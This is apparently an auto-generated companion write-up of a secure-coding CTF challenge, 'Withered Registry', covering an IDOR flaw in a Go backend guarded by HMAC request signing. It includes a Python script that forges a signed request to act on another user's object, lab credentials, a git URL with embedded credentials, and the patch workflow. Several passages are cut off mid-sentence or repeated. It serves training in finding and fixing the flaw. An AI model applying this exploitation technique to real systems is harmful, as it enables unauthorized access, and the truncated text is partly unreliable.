# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D779DA5AFE9567BD`
> Repository: hackthebox/cyber-apocalypse-ctf-2026
> Original path: securecoding/Withered registry/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/securecoding/Withered%20registry/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `idor`
**Platform:** Cyber Apocalypse CTF 2026
**Difficulty:** 

## Description

Withered Registry 26th June 2026 Prepared By: Pyp Challenge Author(s): Pyp Difficulty: Medium

## Concept

Withered Registry 26th June 2026 Prepared By: Pyp Challenge Author(s): Pyp Difficulty: Medium

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Go HTTP handler and middleware analysis
- Android APK and native-library reversing
- HMAC request-signing concepts
- Authentication and authorization boundaries
- BOLA and IDOR analysis
- Basic Git and pull-request workflow

## Tools

curl, python, strings, git, jadx, frida

## Phases

### analysis: Application access

The web application is served at: The landing page is a public chronicle. Sign in at /app/login; an authenticated scribe then lands on their own house desk. The seeded accounts represent the current canonical houses: Signing in as rin exposes only Free Clans records. Veylen Marr serves as the Registry Hand and can access the Registry Crown Desk because his authenticated account is assigned custody of the Ash-Vault roll. Ash-Vault begins at sworn standing. A crown-standing house exposes an additi

**Expected:** http://[IP]:[PORT]/app/
...
rin      / salt-vein-7732       Free Clans, common
veylen   / registry-hand-9051   Registry Hand, sworn custodian
damas    / brass-scale-2240     Eastreach, common
cassian  / corrected-line-6618  Vaultrune, common

### analysis: Field slate

Download the Android client and checksum from the authenticated home desk or: The slate lets an authenticated scribe affirm their house's standing. Its UI only ever affirms the scribe's own house, so the backing route and its signing format are not visible from normal use and must be recovered from the client.

**Expected:** http://[IP]:[PORT]/registry.apk
http://[IP]:[PORT]/registry.apk.sha256

### analysis: The signing scheme

Once the key is recovered, SigningInterceptor shows exactly what is signed. The HMAC input is a newline-joined canonical string: The HMAC-SHA256 of that string, keyed with the reconstructed ASCII slate key, is sent in X-Slate-Seal, and the same timestamp is echoed in X-Slate-Ts. The relay path excludes the /app prefix because the perimeter strips that mount before forwarding, so the value signed for the recognition call is /rite/recognise, not /app/rite/recognise. The leading slash remains part

**Expected:** timestamp + "\n" + method + "\n" + relay_path + "\n" + sha256(body)

### analysis: Issuing a foreign writ

The signature covers the body, so changing house_id after signing would invalidate it. That does not create authorization. An attacker who holds the shared key chooses a foreign house_id first and then signs those exact bytes. The relay confirms that the submitted body was not altered, but never checks whether the authenticated scribe may act on the object named inside it. The following request logs in as Rin through the JSON API, keeps the resulting session cookie, signs a body naming Ash-Vault

```python
import hashlib, hmac, time, requests

KEY = b""
body = b'{"house_id":"ashvault"}'
ts = str(int(time.time()))
canonical = "\n".join([ts, "POST", "/rite/recognise", hashlib.sha256(body).hexdigest()])
seal = hmac.new(KEY, canonical.encode(), hashlib.sha256).hexdigest()

s = requests.Session()
s.post(
    "http://[IP]:[PORT]/app/api/login",
    json={"username": "rin", "password": "salt-vein-7732"},
).raise_for_status()

r = s.post(
    "http://[IP]:[PORT]/app/rite/recognise",
    data=body,
    headers={"Content-Type": "application/json", "X-Slate-Ts": ts, "X-Slate-Seal": seal},
)
r.raise_for_status()
print(r.json())
```

### analysis: Repository access

The relevant backend files are: auth.go establishes the session principal. The decree read path already uses ownsHouse to reject cross-house reads.

```bash
git clone http://htb_developer:HTBDeveloperPassword@[IP]:[PORT]/git/core_application.git
cd core_application
git checkout -b developer
```

**Expected:** registry-backend/internal/server/
|-- routes.go      # recognition and read handlers
|-- signing.go     # slate signature validation
`-- authz.go       # principal-to-house authorization helpers

### analysis: Request-controlled object scope

The vulnerable handler takes the target house from the request itself. targetHouse reads house_id from either the query string or the JSON body, and the result is passed straight into the grant: The authenticated principal p is present, but it is used only to fill the audit name on the writ. It does not constrain which house is raised. A signed-in Free Clans scribe can therefore submit a validly sealed request naming ashvault and raise a house they do not serve. This is a broken-object-level-aut

```go
house := targetHouse(r, &body)
writ, err := s.store.GrantCrownWrit(house, p.Username)
```

**Expected:** the result is passed straight into the grant: The authenticated principal p is present, but it is used only to fill the audit name on the writ.

### analysis: Submitting the Patch

The push creates a pull request. Follow its status at:

```bash
git add registry-backend/internal/server/routes.go
git commit -m "bind recognition to the authenticated house"
git push -u origin developer
```

**Expected:** http://[IP]:[PORT]/pulls

### flag_recovery: Getting the Flag

After the hard and soft validation gates pass:

```bash
curl -s http://[IP]:[PORT]/flag | jq
```

## Source

- Repository: `hackthebox/cyber-apocalypse-ctf-2026`
- Path: `securecoding/Withered registry/README.md`
- Commit: `9f0a3510866870cff3447ad1a21645c1c911d753`
- URL: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/securecoding/Withered%20registry/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
